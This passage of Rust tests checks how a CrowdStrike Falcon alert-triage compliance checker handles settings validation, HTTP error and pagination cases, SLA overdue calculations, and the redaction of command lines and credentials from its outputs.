        assert!(portable::verify_judged(bytes.as_slice(), &expected, [RULE], &[JUDGE]).is_err());
    }

    #[test]
    fn parameter_validation_and_normalization_contracts() {
        for option in SEVERITY_OPTIONS {
            assert!(MINIMUM_SEVERITY.accepts(&SettingValue::Label {
                label: (*option).to_owned(),
            }));
            assert_eq!(
                MINIMUM_SEVERITY.normalized(SettingValue::Label {
                    label: format!("  {}  ", option.to_ascii_uppercase()),
                }),
                SettingValue::Label {
                    label: (*option).to_owned(),
                }
            );
        }
        assert!(!MINIMUM_SEVERITY.accepts(&SettingValue::Label {
            label: "urgent".to_owned(),
        }));
        assert!(!MINIMUM_SEVERITY.accepts(&SettingValue::Label {
            label: String::new(),
        }));

        for sla_param in [
            CRITICAL_TRIAGE_SLA_HOURS,
            HIGH_TRIAGE_SLA_HOURS,
            MEDIUM_TRIAGE_SLA_HOURS,
            LOW_TRIAGE_SLA_HOURS,
            INFORMATIONAL_TRIAGE_SLA_HOURS,
        ] {
            assert!(sla_param.accepts(&SettingValue::Label {
                label: "1".to_owned(),
            }));
            assert!(sla_param.accepts(&SettingValue::Label {
                label: u32::MAX.to_string(),
            }));
            for bad in ["0", "01", "-1", "1.5", "", "24h"] {
                assert!(
                    !sla_param.accepts(&SettingValue::Label {
                        label: bad.to_owned(),
                    }),
                    "{} should reject `{bad}`",
                    sla_param.key
                );
            }
        }
        assert_eq!(PARAMETER_INPUTS.len(), 6);
        assert_eq!(PARAMETER_INPUTS[0].input.control, Control::Choice);
        for input in &PARAMETER_INPUTS[1..] {
            assert_eq!(input.input.control, Control::Hours);
            assert_eq!(input.input.bounds, Some(Bounds { min: 1, max: None }));
        }
        let default_settings = unset_alerts_settings();
        assert!(
            default_settings
                .all()
                .iter()
                .all(|setting| setting.state == SettingState::Unset)
        );
    }

    #[tokio::test]
    async fn http_403_401_429_and_truncated_pagination_yield_insufficient_evidence_never_pass() {
        let now = Utc::now();
        let settings = alerts_settings(Some("high"), Some(4), Some(24), None, None, None);

        // 1. 403 Missing Alerts: READ -> insufficient_evidence (MissingPermission), and does NOT
        // block Hosts: READ sensor-coverage check!
        let fake = FakeFalcon::start().await;
        fake.serve_all_covered(now);
        fake.set(
            &alerts_query_path(None),
            vec![Page::json_status(
                StatusCode::FORBIDDEN,
                json!({
                    "errors": [{
                        "code": 403,
                        "message": "access denied, authorization failed (missing Alerts: READ)"
                    }]
                }),
            )],
        );
        let (_dir, file) = secret_file();
        let config = Config::fixture_with_backoff(
            WORKSPACE,
            fake.origin.clone(),
            CLIENT_ID,
            file,
            FAST_BACKOFF,
        );
        let mut all_settings = RuleSettings::with_sensor_coverage(settings_with(
            Some(7),
            Some(1),
            Some(vec!["SN-LOANER-05"]),
        ));
        all_settings.alerts_triaged = settings.clone();
        let collected = observe_all(
            &config,
            Some(northwind_roster(now)),
            &all_settings,
            crate::crowdstrike_falcon::deadline(),
        )
        .await;
        assert_eq!(collected.receipt.inputs.hosts_error, None);
        assert_eq!(collected.receipt.assessment.outcome, Outcome::Passed);
        assert_eq!(
            collected.receipt.inputs.alerts_error,
            Some(SourceError::ScopeDenied)
        );
        assert!(
            collected
                .receipt
                .inputs
                .missing_scopes
                .contains(&ALERTS_SCOPE.to_owned())
        );
        let alerts_receipt = collected.receipt.alerts_triaged.as_ref().unwrap();
        assert_eq!(
            alerts_receipt.assessment.outcome,
            Outcome::InsufficientEvidence
        );
        assert_eq!(
            alerts_receipt.assessment.coverage_reasons,
            vec![CoverageReason::MissingPermission]
        );
        let (check, _, _) =
            verify_portable_alerts(&collected.receipt.inputs, &settings, collected.started_at);
        assert!(
            check
                .observations()
                .iter()
                .any(|obs| obs.key == "scope-alerts-read" && obs.detail.contains(ALERTS_SCOPE))
        );

        // 1b. 403 on POST /alerts/entities/alerts/v2 -> ScopeDenied -> insufficient_evidence.
        let fake_post_403 = FakeFalcon::start().await;
        fake_post_403.serve_all_covered(now);
        fake_post_403.set(
            &alerts_query_path(None),
            vec![Page::ok(offset_page(
                vec![json!("cid:one")],
                Some(1),
                Some(ALERTS_QUERY_PAGE_LIMIT),
                Some(1),
                Vec::new(),
            ))],
        );
        fake_post_403.set_post(
            ALERTS_ENTITIES_PATH,
            vec![Page::status(StatusCode::FORBIDDEN)],
        );
        let collected = run_alerts_http(&fake_post_403, settings.clone()).await;
        assert_eq!(
            collected.receipt.inputs.alerts_error,
            Some(SourceError::ScopeDenied)
        );
        let outcome = collected
            .receipt
            .alerts_triaged
            .as_ref()
            .unwrap()
            .assessment
            .outcome;
        assert_eq!(outcome, Outcome::InsufficientEvidence);

        // 2. 401 on Alerts v2 -> Authentication (Revoked health, SourceUnavailable, NEVER MissingPermission).
        let fake_401 = FakeFalcon::start().await;
        fake_401.serve_all_covered(now);
        fake_401.set(
            &alerts_query_path(None),
            vec![Page::status(StatusCode::UNAUTHORIZED)],
        );
        let collected = run_alerts_http(&fake_401, settings.clone()).await;
        assert_eq!(
            collected.receipt.inputs.alerts_error,
            Some(SourceError::Authentication)
        );
        assert_eq!(collected.health.state, HealthState::Revoked);
        assert_eq!(collected.health.reason, None);
        let a401 = &collected
            .receipt
            .alerts_triaged
            .as_ref()
            .unwrap()
            .assessment;
        assert_eq!(a401.outcome, Outcome::InsufficientEvidence);
        assert_eq!(
            a401.coverage_reasons,
            vec![CoverageReason::SourceUnavailable]
        );
        assert!(
            !collected
                .receipt
                .inputs
                .missing_scopes
                .contains(&ALERTS_SCOPE.to_owned())
        );

        // 3. 429 beyond retry budget -> RateLimited -> insufficient_evidence.
        let fake_429 = FakeFalcon::start().await;
        fake_429.serve_all_covered(now);
        let rate_limited_pages: Vec<Page> = (0..=(BACKOFF_DOUBLINGS + 2))
            .map(|_| Page::status(StatusCode::TOO_MANY_REQUESTS))
            .collect();
        fake_429.set(&alerts_query_path(None), rate_limited_pages);
        let collected = run_alerts_http(&fake_429, settings.clone()).await;
        assert_eq!(
            collected.receipt.inputs.alerts_error,
            Some(SourceError::RateLimited)
        );
        let a429 = &collected
            .receipt
            .alerts_triaged
            .as_ref()
            .unwrap()
            .assessment;
        assert_eq!(a429.outcome, Outcome::InsufficientEvidence);
        assert_eq!(a429.coverage_reasons, vec![CoverageReason::RateLimit]);
        verify_portable_alerts(&collected.receipt.inputs, &settings, collected.started_at);

        // 4. 429 on POST /alerts/entities/alerts/v2 beyond retry budget -> insufficient_evidence.
        let fake_post_429 = FakeFalcon::start().await;
        fake_post_429.serve_all_covered(now);
        fake_post_429.set(
            &alerts_query_path(None),
            vec![Page::ok(offset_page(
                vec![json!("cid:one")],
                Some(1),
                Some(ALERTS_QUERY_PAGE_LIMIT),
                Some(1),
                Vec::new(),
            ))],
        );
        fake_post_429.set_post(
            ALERTS_ENTITIES_PATH,
            vec![Page::status(StatusCode::TOO_MANY_REQUESTS)],
        );
        let collected = run_alerts_http(&fake_post_429, settings.clone()).await;
        assert_eq!(
            collected.receipt.inputs.alerts_error,
            Some(SourceError::RateLimited)
        );
        let outcome = collected
            .receipt
            .alerts_triaged
            .as_ref()
            .unwrap()
            .assessment
            .outcome;
        assert_eq!(outcome, Outcome::InsufficientEvidence);

        // 5. Pagination ending before meta.pagination.total -> PaginationGap -> insufficient_evidence.
        let fake_trunc = FakeFalcon::start().await;
        fake_trunc.serve_all_covered(now);
        fake_trunc.set(
            &alerts_query_path(None),
            vec![Page::ok(offset_page(
                vec![json!("cid:p1-a"), json!("cid:p1-b")],
                Some(2),
                Some(2),
                Some(4),
                Vec::new(),
            ))],
        );
        fake_trunc.set(
            &alerts_query_path(Some(2)),
            vec![Page::ok(offset_page(
                Vec::new(),
                Some(2),
                Some(2),
                Some(4),
                Vec::new(),
            ))],
        );
        let collected = run_alerts_http(&fake_trunc, settings.clone()).await;
        assert_eq!(
            collected.receipt.inputs.alerts_error,
            Some(SourceError::PaginationGap)
        );
        let a_trunc = &collected
            .receipt
            .alerts_triaged
            .as_ref()
            .unwrap()
            .assessment;
        assert_eq!(a_trunc.outcome, Outcome::InsufficientEvidence);
        assert_eq!(
            a_trunc.coverage_reasons,
            vec![CoverageReason::PaginationGap]
        );
        verify_portable_alerts(&collected.receipt.inputs, &settings, collected.started_at);

        // 6. Entity hydration drops one queried composite_id -> PaginationGap -> insufficient_evidence.
        let fake_drop = FakeFalcon::start().await;
        fake_drop.serve_all_covered(now);
        fake_drop.set(
            &alerts_query_path(None),
            vec![Page::ok(offset_page(
                vec![json!("cid:present"), json!("cid:missing")],
                Some(2),
                Some(ALERTS_QUERY_PAGE_LIMIT),
                Some(2),
                Vec::new(),
            ))],
        );
        fake_drop.set_post(
            ALERTS_ENTITIES_PATH,
            vec![Page::ok(json!({
                "resources": [
                    alert_entity_json(
                        "cid:present",
                        70,
                        "High",
                        "in_progress",
                        now - ChronoDuration::hours(48),
                        now - ChronoDuration::hours(1),
                    )
                ],
                "errors": []
            }))],
        );
        let collected = run_alerts_http(&fake_drop, settings.clone()).await;
        assert_eq!(
            collected.receipt.inputs.alerts_error,
            Some(SourceError::PaginationGap)
        );
        let outcome = collected
            .receipt
            .alerts_triaged
            .as_ref()
            .unwrap()
            .assessment
            .outcome;
        assert_eq!(outcome, Outcome::InsufficientEvidence);
    }

    #[tokio::test]
    async fn http_multipage_multibatch_omits_raw_cmdlines_and_never_leaks_credentials() {
        let captured = Captured::default();
        let writer = captured.clone();
        let subscriber = tracing_subscriber::fmt()
            .with_max_level(tracing::Level::TRACE)
            .with_writer(move || writer.clone())
            .finish();
        let _guard = tracing::subscriber::set_default(subscriber);

        let now = Utc::now();
        let settings = alerts_settings(Some("high"), Some(4), Some(24), None, None, None);

        // Build 105 alert IDs across 2 query pages (60 + 45) so POST /alerts/entities/alerts/v2
        // executes 2 batches (100 + 5), with one overdue reopened High alert carrying raw cmdlines.
        let total = ALERTS_ENTITY_BATCH_SIZE + 5;
        let ids: Vec<String> = (0..total)
            .map(|idx| format!("cid:alert-{idx:03}"))
            .collect();
        let page1_ids: Vec<Value> = ids[..60].iter().map(|id| json!(id)).collect();
        let page2_ids: Vec<Value> = ids[60..].iter().map(|id| json!(id)).collect();

        let batch1_entities: Vec<Value> = ids[..ALERTS_ENTITY_BATCH_SIZE]
            .iter()
            .enumerate()
            .map(|(idx, id)| {
                let (status, created) = if idx == 0 {
                    ("reopened", now - ChronoDuration::hours(36))
                } else {
                    ("new", now - ChronoDuration::hours(1))
                };
                alert_entity_json(
                    id,
                    70,
                    "High",
                    status,
                    created,
                    now - ChronoDuration::minutes(10),
                )
            })
            .collect();
        let batch2_entities: Vec<Value> = ids[ALERTS_ENTITY_BATCH_SIZE..]
            .iter()
            .map(|id| {
                alert_entity_json(
                    id,
                    50,
                    "Medium",
                    "in_progress",
                    now - ChronoDuration::hours(72),
                    now - ChronoDuration::minutes(5),
                )
            })
            .collect();

        let fake = FakeFalcon::start().await;
        fake.serve_extra_endpoints_empty();
        fake.set(
            HOSTS_FIRST_PAGE,
            vec![Page::ok(hosts_page(
                vec![host(
                    "aid-host-42",
                    Some("SN-42"),
                    Some("laptop-42.northwind.example"),
                    Some(now - ChronoDuration::minutes(15)),
                )],
                None,
                None,
                Some(1),
                Vec::new(),
            ))],
        );
        // Include one transient 429 before 200 OK on page 1 to verify retry recovery.
        fake.set(
            &alerts_query_path(None),
            vec![
                Page::status(StatusCode::TOO_MANY_REQUESTS),
                Page::ok(offset_page(
                    page1_ids,
                    Some(60),
                    Some(60),
                    Some(total),
                    Vec::new(),
                )),
            ],
        );
        fake.set(
            &alerts_query_path(Some(60)),
            vec![Page::ok(offset_page(
                page2_ids,
                Some(total),
                Some(60),
                Some(total),
                Vec::new(),
            ))],
        );
        fake.set_post(
            ALERTS_ENTITIES_PATH,
            vec![
                Page::ok(json!({ "resources": batch1_entities, "errors": [] })),
                Page::ok(json!({ "resources": batch2_entities, "errors": [] })),
            ],
        );

        let collected = run_alerts_http(&fake, settings.clone()).await;
        assert_eq!(collected.receipt.inputs.alerts_error, None);
        assert_eq!(collected.receipt.inputs.alerts.len(), total);
        assert_eq!(fake.post_hits(ALERTS_ENTITIES_PATH), 2);
        let posted = fake.posted_bodies(ALERTS_ENTITIES_PATH);
        assert_eq!(posted.len(), 2);
        assert_eq!(
            posted[0]["composite_ids"].as_array().unwrap().len(),
            ALERTS_ENTITY_BATCH_SIZE
        );
        assert_eq!(posted[1]["composite_ids"].as_array().unwrap().len(), 5);

        let alerts_receipt = collected.receipt.alerts_triaged.as_ref().unwrap();
        assert_eq!(alerts_receipt.assessment.outcome, Outcome::Failed);
        assert_eq!(alerts_receipt.assessment.overdue_count, 1);
        assert_eq!(
            alerts_receipt.assessment.overdue_alerts[0].composite_id,
            "cid:alert-000"
        );
        assert_eq!(
            collected.receipt.replay_rule(RULE_ID, Some(&settings)),
            Some(Outcome::Failed)
        );
        assert_eq!(
            alerts_receipt.replay_recorded(&collected.receipt.inputs),
            Some(Outcome::Failed)
        );

        let (check, bundle, verified) =
            verify_portable_alerts(&collected.receipt.inputs, &settings, collected.started_at);
        assert_eq!(verified.outcome, ContractOutcome::Failed);

        let receipt_json = serde_json::to_string(&collected.receipt).unwrap();
        let check_json = serde_json::to_string(&check).unwrap();
        let bundle_json = serde_json::to_string(&bundle).unwrap();
        let logs = String::from_utf8_lossy(&captured.0.lock().unwrap()).into_owned();

        // Acceptance 3: NO raw command lines appear anywhere in receipt, check, bundle, or logs.
        for forbidden_cmdline in [
            "TOP_SECRET_RAW_CMDLINE_1",
            "TOP_SECRET_RAW_CMDLINE_2",
            "TOP_SECRET_RAW_CMDLINE_3",
            "EncodedCommand",
        ] {
            for (surface, text) in [
                ("receipt", receipt_json.as_str()),
                ("check", check_json.as_str()),
                ("bundle", bundle_json.as_str()),
                ("logs", logs.as_str()),
            ] {
                assert!(
                    !text.contains(forbidden_cmdline),
                    "{surface} leaked raw command-line fragment `{forbidden_cmdline}`"
                );
            }
        }

        // Acceptance 4: NO OAuth client secret or bearer token appears in logs, receipt, or exports.
        for secret in [CLIENT_SECRET, ACCESS_TOKEN] {
            for (surface, text) in [
                ("receipt", receipt_json.as_str()),
                ("check", check_json.as_str()),
                ("bundle", bundle_json.as_str()),
                ("logs", logs.as_str()),
            ] {
                assert!(
                    !text.contains(secret),
                    "{surface} leaked credential `{secret}`"
                );
            }
        }
    }

    #[tokio::test]
    async fn alerts_query_clamps_limit_to_10000_window_and_fails_closed_above_ceiling() {
        let now = Utc::now();
        let settings = alerts_settings(Some("high"), Some(4), Some(24), None, None, None);

        // (a) Page 1 returns 2,000 IDs out of total = 4,000 -> Page 2 MUST clamp limit to
        //     8,000 (`offset + limit == 10_000`) and succeed.
        let page2_clamped_path = alerts_query_path(Some(2_000));
        let parsed_page2 =
            Url::parse(&format!("https://api.crowdstrike.com{page2_clamped_path}")).unwrap();
        let page2_limit = parsed_page2
            .query_pairs()
            .find(|(k, _)| k == "limit")
            .map(|(_, v)| v.into_owned());
        let page2_offset = parsed_page2
            .query_pairs()
            .find(|(k, _)| k == "offset")
            .map(|(_, v)| v.into_owned());
        assert_eq!(page2_limit.as_deref(), Some("8000"));
        assert_eq!(page2_offset.as_deref(), Some("2000"));

        let total = 4_000usize;
        let all_ids: Vec<String> = (0..total).map(|i| format!("cid:win-{i:04}")).collect();
        let page1_ids: Vec<Value> = all_ids[..2_000].iter().map(|id| json!(id)).collect();
        let page2_ids: Vec<Value> = all_ids[2_000..].iter().map(|id| json!(id)).collect();
        let created = now - ChronoDuration::hours(1);
        let updated = now - ChronoDuration::minutes(10);
        let entity_batches: Vec<Page> = all_ids
            .chunks(ALERTS_ENTITY_BATCH_SIZE)
            .map(|chunk| {
                let resources: Vec<Value> = chunk
                    .iter()
                    .map(|id| alert_entity_json(id, 70, "High", "new", created, updated))
                    .collect();
                Page::ok(json!({ "resources": resources, "errors": [] }))
            })
            .collect();

        let fake_clamped = FakeFalcon::start().await;
        fake_clamped.serve_all_covered(now);
        fake_clamped.set(
            &alerts_query_path(None),
            vec![Page::ok(offset_page(
                page1_ids,
                Some(2_000),
                Some(2_000),
                Some(total),
                Vec::new(),
            ))],
        );
        fake_clamped.set(
            &page2_clamped_path,
            vec![Page::ok(offset_page(
                page2_ids,
                Some(total),
                Some(8_000),
                Some(total),
                Vec::new(),
            ))],
        );
        fake_clamped.set_post(ALERTS_ENTITIES_PATH, entity_batches);

        let collected = run_alerts_http(&fake_clamped, settings.clone()).await;
        assert_eq!(collected.receipt.inputs.alerts_error, None);
        assert_eq!(collected.receipt.inputs.alerts.len(), total);
        assert_eq!(fake_clamped.hits(&page2_clamped_path), 1);
        assert_eq!(
            collected
                .receipt
                .alerts_triaged
                .as_ref()
                .unwrap()
                .assessment
                .outcome,
            Outcome::Passed
        );

        // (b) `offset >= 10_000` while `seen < total` immediately returns PaginationGap without
        //     issuing another HTTP request.
        let mut unclamped_url = Url::parse("https://api.crowdstrike.com").unwrap();
        unclamped_url.set_path("/alerts/queries/alerts/v2");
        unclamped_url
            .query_pairs_mut()
            .append_pair("filter", ALERTS_QUERY_FILTER)
            .append_pair("limit", &ALERTS_QUERY_PAGE_LIMIT.to_string())
            .append_pair("offset", &ALERTS_QUERY_MAX_WINDOW.to_string());
        let unclamped_10000_path = format!(
            "{}?{}",
            unclamped_url.path(),
            unclamped_url.query().unwrap()
        );
        let clamped_10000_path = alerts_query_path(Some(ALERTS_QUERY_MAX_WINDOW));

        let fake_ceiling = FakeFalcon::start().await;
        fake_ceiling.serve_all_covered(now);
        fake_ceiling.set(
            &alerts_query_path(None),
            vec![Page::ok(offset_page(
                vec![json!("cid:page-1-only")],
                Some(ALERTS_QUERY_MAX_WINDOW),
                Some(ALERTS_QUERY_PAGE_LIMIT),
                Some(ALERTS_QUERY_MAX_WINDOW + 1),
                Vec::new(),
            ))],
        );
        let col_ceiling = run_alerts_http(&fake_ceiling, settings).await;
        assert_eq!(
            col_ceiling.receipt.inputs.alerts_error,
            Some(SourceError::PaginationGap)
        );
        assert_eq!(fake_ceiling.hits(&alerts_query_path(None)), 1);
        assert_eq!(fake_ceiling.hits(&clamped_10000_path), 0);
        assert_eq!(fake_ceiling.hits(&unclamped_10000_path), 0);
        assert_eq!(fake_ceiling.post_hits(ALERTS_ENTITIES_PATH), 0);
        let ass_ceiling = &col_ceiling
            .receipt
            .alerts_triaged
            .as_ref()
            .unwrap()
            .assessment;
        assert_eq!(ass_ceiling.outcome, Outcome::InsufficientEvidence);
        assert_eq!(
            ass_ceiling.coverage_reasons,
            vec![CoverageReason::PaginationGap]
        );
    }

    #[tokio::test]
    async fn alerts_falls_back_to_top_level_agent_id_when_device_omitted() {
        let now = Utc::now();
        let settings = alerts_settings(Some("high"), Some(4), Some(24), None, None, None);

        let fake = FakeFalcon::start().await;
        fake.serve_all_covered(now);
        fake.set(
            &alerts_query_path(None),
            vec![Page::ok(offset_page(
                vec![
                    json!("cid:idp-no-device"),
                    json!("cid:idp-blank-device"),
                    json!("cid:epp-prefers-device"),
                ],
                Some(3),
                Some(ALERTS_QUERY_PAGE_LIMIT),
                Some(3),
                Vec::new(),
            ))],
        );
        let overdue_created = (now - ChronoDuration::hours(36)).to_rfc3339();
        let fresh_created = (now - ChronoDuration::hours(1)).to_rfc3339();
        let updated = (now - ChronoDuration::minutes(10)).to_rfc3339();
        fake.set_post(
            ALERTS_ENTITIES_PATH,
            vec![Page::ok(json!({
                "resources": [
                    {
                        "composite_id": "cid:idp-no-device",
                        "severity": 70,
                        "severity_name": "High",
                        "status": "new",
                        "product": "idp",
                        "tactic": "Credential Access",
                        "technique": "Kerberoasting",
                        "agent_id": "aid-idp-42",
                        "created_timestamp": overdue_created,
                        "updated_timestamp": updated
                    },
                    {
                        "composite_id": "cid:idp-blank-device",
                        "severity": 70,
                        "severity_name": "High",
                        "status": "in_progress",
                        "product": "mobile",
                        "agent_id": "aid-mobile-77",
                        "device": {
                            "device_id": "   ",
                            "hostname": "iphone-77"
                        },
                        "created_timestamp": fresh_created,
                        "updated_timestamp": updated
                    },
                    {
                        "composite_id": "cid:epp-prefers-device",
                        "severity": 70,
                        "severity_name": "High",
                        "status": "new",
                        "product": "epp",
                        "agent_id": "aid-top-ignored",
                        "device": {
                            "device_id": "aid-device-primary",
                            "hostname": "laptop-1"
                        },
                        "created_timestamp": fresh_created,
                        "updated_timestamp": updated
                    }
                ],
                "errors": []
            }))],
        );

        let collected = run_alerts_http(&fake, settings.clone()).await;
        assert_eq!(collected.receipt.inputs.alerts_error, None);
        let by_id: BTreeMap<&str, &Alert> = collected
            .receipt
            .inputs
            .alerts
            .iter()
            .map(|a| (a.composite_id.as_str(), a))
            .collect();
        assert_eq!(
            by_id["cid:idp-no-device"].device_id.as_deref(),
            Some("aid-idp-42")
        );
        assert_eq!(
            by_id["cid:idp-blank-device"].device_id.as_deref(),
            Some("aid-mobile-77")
        );
        assert_eq!(
            by_id["cid:epp-prefers-device"].device_id.as_deref(),
            Some("aid-device-primary")
        );

        let stored = collected.receipt.alerts_triaged.as_ref().unwrap();
        assert_eq!(stored.assessment.outcome, Outcome::Failed);
        let (check, _, _) =
            verify_portable_alerts(&collected.receipt.inputs, &settings, collected.started_at);
        let obs = check
            .observations()
            .iter()
            .find(|obs| obs.key == "alert-cid:idp-no-device")
            .expect("overdue non-EPP alert observation missing");
        assert!(
            obs.detail.contains("host ID aid-idp-42"),
            "observation should report top-level agent_id: {}",
            obs.detail
        );
        assert!(!obs.detail.contains("host ID unknown"));
    }

    #[test]
    fn out_of_scope_severity_corrupt_timestamp_and_subsecond_overdue_age_handling() {
        let now = Utc.with_ymd_and_hms(2026, 12, 9, 12, 0, 0).unwrap();
        let high_settings = alerts_settings(Some("high"), Some(4), Some(24), None, None, None);
        let info_settings = alerts_settings(
            Some("informational"),
            Some(4),
            Some(24),
            Some(48),
            Some(72),
            Some(168),
        );

        // (a) +1s clock-skewed High alert + corrupt-timestamp Informational and Low alerts
        //     pass when minimum_severity = "high", and replay to InsufficientEvidence when
        //     minimum_severity is lowered to "informational".
        let mut inputs = Inputs::empty(now);
        inputs.alerts = vec![
            sample_alert(
                "cid:high-plus-1s-skew",
                Some(70),
                Some("High"),
                Some("new"),
                Some(now + ChronoDuration::seconds(1)),
                None,
            ),
            sample_alert(
                "cid:info-missing-ts",
                Some(10),
                Some("Informational"),
                Some("new"),
                None,
                None,
            ),
            sample_alert(
                "cid:low-far-future-ts",
                Some(30),
                Some("Low"),
                Some("in_progress"),
                Some(now + ChronoDuration::hours(5)),
                None,
            ),
        ];

        let high_assessment = assess(&inputs, &high_settings);
        assert_eq!(high_assessment.outcome, Outcome::Passed);
        assert_eq!(high_assessment.total_alerts, 3);
        assert_eq!(high_assessment.open_alerts, 1);
        assert_eq!(high_assessment.in_scope_open_alerts, 1);
        assert_eq!(high_assessment.corrupt_timestamp_alerts, 2);

        let receipt = RuleReceipt::new(&inputs, &high_settings);
        assert_eq!(receipt.replay_recorded(&inputs), Some(Outcome::Passed));
        assert_eq!(
            receipt.replay(&inputs, &info_settings).outcome,
            Outcome::InsufficientEvidence
        );

        let (_check_high, bundle_high, verified_high) =
            verify_portable_alerts(&inputs, &high_settings, now - ChronoDuration::seconds(5));
        assert_eq!(verified_high.outcome, ContractOutcome::Passed);

        // Portable JudgedInputs exported under "high" replays to InsufficientEvidence when
        // evaluated under "informational".
        let exported_judged = bundle_high.record["judged"].clone();
        assert_eq!(
            (JUDGE.judge)(&Judged {
                settings: info_settings.clone(),
                judged: &exported_judged,
                finished_at: now,
            }),
            Some(ContractOutcome::InsufficientEvidence)
        );
        verify_portable_alerts(&inputs, &info_settings, now - ChronoDuration::seconds(5));

        // Exact +2 min skew boundary passes; +2m1s on in-scope High fails closed.
        let mut exact_skew = Inputs::empty(now);
        exact_skew.alerts = vec![sample_alert(
            "cid:high-skew-boundary",
            Some(70),
            Some("High"),
            Some("new"),
            Some(now + MAX_CLOCK_SKEW),
            None,
        )];
        assert_eq!(assess(&exact_skew, &high_settings).outcome, Outcome::Passed);
        verify_portable_alerts(
            &exact_skew,
            &high_settings,
            now - ChronoDuration::seconds(5),
        );

        exact_skew.alerts[0].created_timestamp =
            Some(now + MAX_CLOCK_SKEW + ChronoDuration::seconds(1));
        assert_eq!(
            assess(&exact_skew, &high_settings).outcome,
            Outcome::InsufficientEvidence
        );

        // (b) Overdue alert at 24h + 500ms (24h SLA) fails and NEVER prints
        //     "24 hours (24h, SLA 24h)".
        let mut subsec_500ms = Inputs::empty(now);
        subsec_500ms.alerts = vec![sample_alert(
            "cid:high-subsec-500ms",
            Some(70),
            Some("High"),
            Some("new"),
            Some(now - ChronoDuration::hours(24) - ChronoDuration::milliseconds(500)),
            None,
        )];
        let a_500ms = assess(&subsec_500ms, &high_settings);
        assert_eq!(a_500ms.outcome, Outcome::Failed);
        assert_eq!(a_500ms.overdue_count, 1);
        assert_eq!(a_500ms.overdue_alerts[0].age_hours, 24);
        assert_eq!(a_500ms.overdue_alerts[0].age_seconds, 24 * 3_600);
        assert_eq!(a_500ms.overdue_alerts[0].age_subsec_nanos, 500_000_000);

        let (check_500ms, _, _) = verify_portable_alerts(
            &subsec_500ms,
            &high_settings,
            now - ChronoDuration::seconds(5),
        );
        let obs_500ms = check_500ms
            .observations()
            .iter()
            .find(|obs| obs.key == "alert-cid:high-subsec-500ms")
            .expect("500ms overdue observation missing");
        assert!(
            !obs_500ms.detail.contains("24 hours (24h, SLA 24h)"),
            "subsecond overdue alert truncated display: {}",
            obs_500ms.detail
        );
        assert!(
            obs_500ms
                .detail
                .contains("age 24 hours 0 minutes 0.500 seconds (>24h, SLA 24h)"),
            "unexpected subsecond overdue display: {}",
            obs_500ms.detail
        );

        // Sub-millisecond overdue alert (24h + 1ns) also renders unambiguously.
        let mut subsec_1ns = Inputs::empty(now);
        subsec_1ns.alerts = vec![sample_alert(
            "cid:high-subsec-1ns",
            Some(70),
            Some("High"),
            Some("new"),
            Some(now - ChronoDuration::hours(24) - ChronoDuration::nanoseconds(1)),
            None,
        )];
        let a_1ns = assess(&subsec_1ns, &high_settings);
        assert_eq!(a_1ns.outcome, Outcome::Failed);
        assert_eq!(a_1ns.overdue_alerts[0].age_subsec_nanos, 1);
        let (check_1ns, _, _) = verify_portable_alerts(
            &subsec_1ns,
            &high_settings,
            now - ChronoDuration::seconds(5),
        );
        let obs_1ns = check_1ns
            .observations()
            .iter()
            .find(|obs| obs.key == "alert-cid:high-subsec-1ns")
            .expect("1ns overdue observation missing");
        assert!(!obs_1ns.detail.contains("24 hours (24h, SLA 24h)"));
        assert!(
            obs_1ns.detail.contains("age >24 hours (>24h, SLA 24h)"),
            "unexpected sub-millisecond overdue display: {}",
            obs_1ns.detail
        );
    }
}
